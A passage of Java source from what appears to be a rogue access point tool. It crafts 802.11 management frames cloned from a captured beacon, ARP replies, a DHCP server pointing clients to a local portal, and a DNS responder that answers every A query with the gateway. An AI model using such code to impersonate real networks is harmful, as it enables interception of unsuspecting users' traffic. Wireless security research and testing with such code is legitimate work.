        head[0] = 0x50;
        System.arraycopy(client, 0, head, 4, 6);
        for (int i = 24; i < 32; i++) head[i] = 0;
        return concat(head, tagsWithout(beacon, false));
    }

    public static byte[] authResponse(byte[] bssid, byte[] client, int seq) {
        byte[] body = {0, 0, 2, 0, 0, 0};
        return mgmtFrame(0xB0, bssid, client, body, seq);
    }

    public static byte[] assocResponse(byte[] beacon, byte[] bssid, byte[] client,
                                       boolean reassoc, int seq) {
        int capability = (beacon[34] & 0xFF) | ((beacon[35] & 0xFF) << 8);
        ByteArrayOutputStream body = new ByteArrayOutputStream();
        body.write(capability & 0xFF);
        body.write((capability >> 8) & 0xFF);
        body.write(0);
        body.write(0);
        body.write(0x01);
        body.write(0xC0);
        byte[] tags = tagsWithout(beacon, true);
        body.write(tags, 0, tags.length);
        return mgmtFrame(reassoc ? 0x30 : 0x10, bssid, client, body.toByteArray(), seq);
    }

    private static byte[] tagsWithout(byte[] beacon, boolean dropSsid) {
        ByteArrayOutputStream kept = new ByteArrayOutputStream();
        int i = 36;
        while (i + 2 <= beacon.length) {
            int tag = beacon[i] & 0xFF;
            int len = beacon[i + 1] & 0xFF;
            if (i + 2 + len > beacon.length) break;
            if (tag != 5 && !(dropSsid && (tag == 0 || tag == 3))) {
                kept.write(beacon, i, 2 + len);
            }
            i += 2 + len;
        }
        return kept.toByteArray();
    }

    private static byte[] mgmtFrame(int fc0, byte[] bssid, byte[] dest, byte[] body, int seq) {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        out.write(fc0);
        out.write(0x00);
        out.write(0x00);
        out.write(0x00);
        out.write(dest, 0, 6);
        out.write(bssid, 0, 6);
        out.write(bssid, 0, 6);
        out.write((seq & 0xFFF) << 4);
        out.write(((seq & 0xFFF) >> 4) & 0xFF);
        out.write(body, 0, body.length);
        return out.toByteArray();
    }

    /** From-DS data frame carrying LLC/SNAP + payload. */
    public static byte[] dataFrame(byte[] bssid, byte[] client, byte[] payload, byte[] dest) {
        byte[] to = dest == null ? bssid : dest;
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        out.write(0x08);
        out.write(0x02);
        out.write(0x00);
        out.write(0x00);
        out.write(client, 0, 6);
        out.write(bssid, 0, 6);
        out.write(to, 0, 6);
        out.write(0x00);
        out.write(0x00);
        out.write(payload, 0, payload.length);
        return out.toByteArray();
    }

    public static byte[] ackFrame(byte[] client) {
        byte[] frame = new byte[10];
        frame[0] = (byte) 0xD4;
        System.arraycopy(client, 0, frame, 4, 6);
        return frame;
    }

    private static byte[] arpReply(byte[] bssid, byte[] ip, byte[] senderMac, byte[] senderIp) {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        out.write(0);
        out.write(1);
        out.write(0x08);
        out.write(0x00);
        out.write(6);
        out.write(4);
        out.write(0);
        out.write(2);
        out.write(bssid, 0, 6);
        out.write(ip, 0, 4);
        out.write(senderMac, 0, 6);
        out.write(senderIp, 0, 4);
        return out.toByteArray();
    }

    // ------------------------------------------------------------------ DHCP / DNS bytes

    /** An OFFER (2) or ACK (5) for a BOOTP request; null when it is not a request. */
    public static byte[] dhcpReply(byte[] request, String yiaddr) {
        if (request.length < 240 || request[0] != 1) return null;
        Map<Integer, byte[]> options = dhcpOptions(Arrays.copyOfRange(request, 240, request.length));
        byte[] kind = options.get(53);
        if (kind == null || kind.length < 1 || (kind[0] != 1 && kind[0] != 3)) return null;
        int replyKind = kind[0] == 1 ? 2 : 5;
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        out.write(2);
        out.write(1);
        out.write(6);
        out.write(0);
        out.write(request, 4, 4);                 // xid
        out.write(0);
        out.write(0);
        out.write(0x80);
        out.write(0x00);                          // flags: broadcast
        for (int i = 0; i < 4; i++) out.write(0); // ciaddr
        out.write(ip(yiaddr), 0, 4);
        for (int i = 0; i < 4; i++) out.write(0); // siaddr
        for (int i = 0; i < 4; i++) out.write(0); // giaddr
        out.write(request, 28, 16);               // chaddr
        for (int i = 0; i < 64 + 128; i++) out.write(0);
        out.write(0x63);
        out.write(0x82);
        out.write(0x53);
        out.write(0x63);
        option(out, 53, new byte[]{(byte) replyKind});
        option(out, 54, ip(GATEWAY));
        option(out, 51, new byte[]{
                (byte) (LEASE_SECONDS >> 24), (byte) (LEASE_SECONDS >> 16),
                (byte) (LEASE_SECONDS >> 8), (byte) LEASE_SECONDS});
        option(out, 1, ip(NETMASK));
        option(out, 3, ip(GATEWAY));
        option(out, 6, ip(GATEWAY));
        byte[] portal = ("http://" + GATEWAY + "/").getBytes(StandardCharsets.US_ASCII);
        option(out, 114, portal);
        out.write(255);
        return out.toByteArray();
    }

    private static void option(ByteArrayOutputStream out, int code, byte[] value) {
        out.write(code);
        out.write(value.length);
        out.write(value, 0, value.length);
    }

    private static Map<Integer, byte[]> dhcpOptions(byte[] raw) {
        Map<Integer, byte[]> options = new HashMap<>();
        int index = 0;
        while (index < raw.length) {
            int code = raw[index] & 0xFF;
            if (code == 0) {
                index++;
                continue;
            }
            if (code == 255 || index + 1 >= raw.length) break;
            int length = raw[index + 1] & 0xFF;
            int end = Math.min(raw.length, index + 2 + length);
            options.put(code, Arrays.copyOfRange(raw, index + 2, end));
            index += 2 + length;
        }
        return options;
    }

    /** Answer every A query with the gateway; other types get an empty, valid reply. */
    public static byte[] dnsReply(byte[] query, String answer) {
        if (query.length < 12) return null;
        int flags = ((query[2] & 0xFF) << 8) | (query[3] & 0xFF);
        int questions = ((query[4] & 0xFF) << 8) | (query[5] & 0xFF);
        if ((flags & 0x8000) != 0 || questions < 1) return null;
        int index = 12;
        boolean ended = false;
        while (index < query.length && query[index] != 0) {
            int length = query[index] & 0xFF;
            if ((length & 0xC0) != 0) {
                index += 2;
                ended = true;
                break;
            }
            index += 1 + length;
        }
        if (!ended) {
            if (index >= query.length) return null;
            index += 1;
        }
        if (index + 4 > query.length) return null;
        byte[] question = Arrays.copyOfRange(query, 12, index + 4);
        int qtype = ((query[index] & 0xFF) << 8) | (query[index + 1] & 0xFF);
        int ident = ((query[0] & 0xFF) << 8) | (query[1] & 0xFF);
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        dnsHeader(out, ident, qtype == 1 ? 1 : 0);
        out.write(question, 0, question.length);
        if (qtype == 1) {
            out.write(0xC0);
            out.write(0x0C);
            out.write(0);
            out.write(1);
            out.write(0);
            out.write(1);
            out.write(0);
            out.write(0);
            out.write(0);
            out.write(0);
            out.write(0);
            out.write(4);
            out.write(ip(answer), 0, 4);
        }
        return out.toByteArray();
    }

    private static void dnsHeader(ByteArrayOutputStream out, int ident, int answers) {
        out.write((ident >> 8) & 0xFF);
        out.write(ident & 0xFF);
        out.write(0x81);
        out.write(0x80);
        out.write(0);
        out.write(1);
        out.write(0);
        out.write(answers);
        out.write(0);
        out.write(0);
        out.write(0);
        out.write(0);
    }

    public static String dnsName(byte[] query) {
        if (query.length < 13) return "";
        StringBuilder name = new StringBuilder();
        int index = 12;
        while (index < query.length && query[index] != 0) {
            int length = query[index] & 0xFF;
            if ((length & 0xC0) != 0) break;
            if (index + 1 + length > query.length) break;
            if (name.length() > 0) name.append('.');
            name.append(new String(query, index + 1, length, StandardCharsets.ISO_8859_1));
            index += 1 + length;
        }
        return name.length() > 120 ? name.substring(0, 120) : name.toString();
    }

    // ------------------------------------------------------------------ IP / TCP bytes

    public static byte[] ipv4(String src, String dst, int protocol, byte[] payload) {
        byte[] header = new byte[20];
        header[0] = 0x45;
        int total = 20 + payload.length;
        header[2] = (byte) (total >> 8);
        header[3] = (byte) total;
        header[6] = 0x40;
        header[8] = 64;
        header[9] = (byte) protocol;
        System.arraycopy(ip(src), 0, header, 12, 4);
        System.arraycopy(ip(dst), 0, header, 16, 4);
        int checksum = checksum(header, 0, 20);
        header[10] = (byte) (checksum >> 8);
        header[11] = (byte) checksum;
        return concat(header, payload);
    }

    public static byte[] udp(int sport, int dport, byte[] payload) {
        int length = 8 + payload.length;
        byte[] header = {
                (byte) (sport >> 8), (byte) sport, (byte) (dport >> 8), (byte) dport,
                (byte) (length >> 8), (byte) length, 0, 0};
        return concat(header, payload);
    }

    public static byte[] tcp(String srcIp, String dstIp, int sport, int dport,
                             long seq, long ack, int flags, byte[] payload) {
        byte[] segment = new byte[20 + payload.length];
        segment[0] = (byte) (sport >> 8);
        segment[1] = (byte) sport;
        segment[2] = (byte) (dport >> 8);
        segment[3] = (byte) dport;
        writeU32(segment, 4, seq);
        writeU32(segment, 8, ack);
        segment[12] = 0x50;
        segment[13] = (byte) flags;
        segment[14] = (byte) 0xFA;
        segment[15] = (byte) 0xF0;                // window 64240
        System.arraycopy(payload, 0, segment, 20, payload.length);
        byte[] src = ip(srcIp);
        byte[] dst = ip(dstIp);
        byte[] pseudo = new byte[12 + segment.length];
        System.arraycopy(src, 0, pseudo, 0, 4);
        System.arraycopy(dst, 0, pseudo, 4, 4);
        pseudo[9] = 6;
        pseudo[10] = (byte) (segment.length >> 8);
        pseudo[11] = (byte) segment.length;
        System.arraycopy(segment, 0, pseudo, 12, segment.length);
        int checksum = checksum(pseudo, 0, pseudo.length);
        segment[16] = (byte) (checksum >> 8);
        segment[17] = (byte) checksum;
        return segment;
    }

    // ------------------------------------------------------------------ small helpers

    private static int checksum(byte[] data, int offset, int length) {
        int total = 0;
        int end = offset + length;
        for (int i = offset; i < end; i += 2) {
            int high = data[i] & 0xFF;
            int low = i + 1 < end ? data[i + 1] & 0xFF : 0;
            total += (high << 8) | low;
            while ((total >> 16) != 0) total = (total & 0xFFFF) + (total >> 16);
        }
        return (~total) & 0xFFFF;
    }

    private static byte[] ip(String text) {
        String[] parts = text.split("\\.");
        byte[] out = new byte[4];
        for (int i = 0; i < 4 && i < parts.length; i++) {
            try {
                out[i] = (byte) Integer.parseInt(parts[i]);
            } catch (NumberFormatException ignored) {
                out[i] = 0;
            }
        }
        return out;
    }

    private static String ipText(byte[] packet, int offset) {
        return (packet[offset] & 0xFF) + "." + (packet[offset + 1] & 0xFF) + "."
                + (packet[offset + 2] & 0xFF) + "." + (packet[offset + 3] & 0xFF);
    }

    private static long readU32(byte[] data, int offset) {
        return ((long) (data[offset] & 0xFF) << 24) | ((data[offset + 1] & 0xFF) << 16)
                | ((data[offset + 2] & 0xFF) << 8) | (data[offset + 3] & 0xFF);
    }

    private static void writeU32(byte[] data, int offset, long value) {
        data[offset] = (byte) (value >>> 24);
        data[offset + 1] = (byte) (value >>> 16);
        data[offset + 2] = (byte) (value >>> 8);
        data[offset + 3] = (byte) value;
    }

    private static byte[] concat(byte[] first, byte[] second) {
        byte[] out = new byte[first.length + second.length];
        System.arraycopy(first, 0, out, 0, first.length);
        System.arraycopy(second, 0, out, first.length, second.length);
        return out;
    }

    private static int indexOf(byte[] data, byte[] pattern) {
        outer:
        for (int i = 0; i + pattern.length <= data.length; i++) {
            for (int j = 0; j < pattern.length; j++) {
                if (data[i + j] != pattern[j]) continue outer;
            }
            return i;
        }
        return -1;
    }

    private static boolean isZero(byte[] data) {
        for (byte value : data) if (value != 0) return false;
        return true;
    }

    private static byte[] rawMac(String text) {
        String[] parts = text.replace('-', ':').split(":");
        byte[] out = new byte[6];
        for (int i = 0; i < 6 && i < parts.length; i++) {
            try {
                out[i] = (byte) Integer.parseInt(parts[i], 16);
            } catch (NumberFormatException ignored) {
                out[i] = 0;
            }
        }
        return out;
    }

    private static void sleep(long millis) {
        try {
            Thread.sleep(millis);
        } catch (InterruptedException interrupted) {
            Thread.currentThread().interrupt();
        }
    }

    /** MAC text helper so the AP has no dependency on the engine's Mac class. */
    static final class Mac {
        static String text(byte[] raw) {
            if (raw == null) return "";
            StringBuilder out = new StringBuilder();
            for (int i = 0; i < raw.length && i < 6; i++) {
                if (i > 0) out.append(':');
                out.append(String.format(Locale.US, "%02x", raw[i] & 0xFF));
            }
            return out.toString();
        }
    }
}
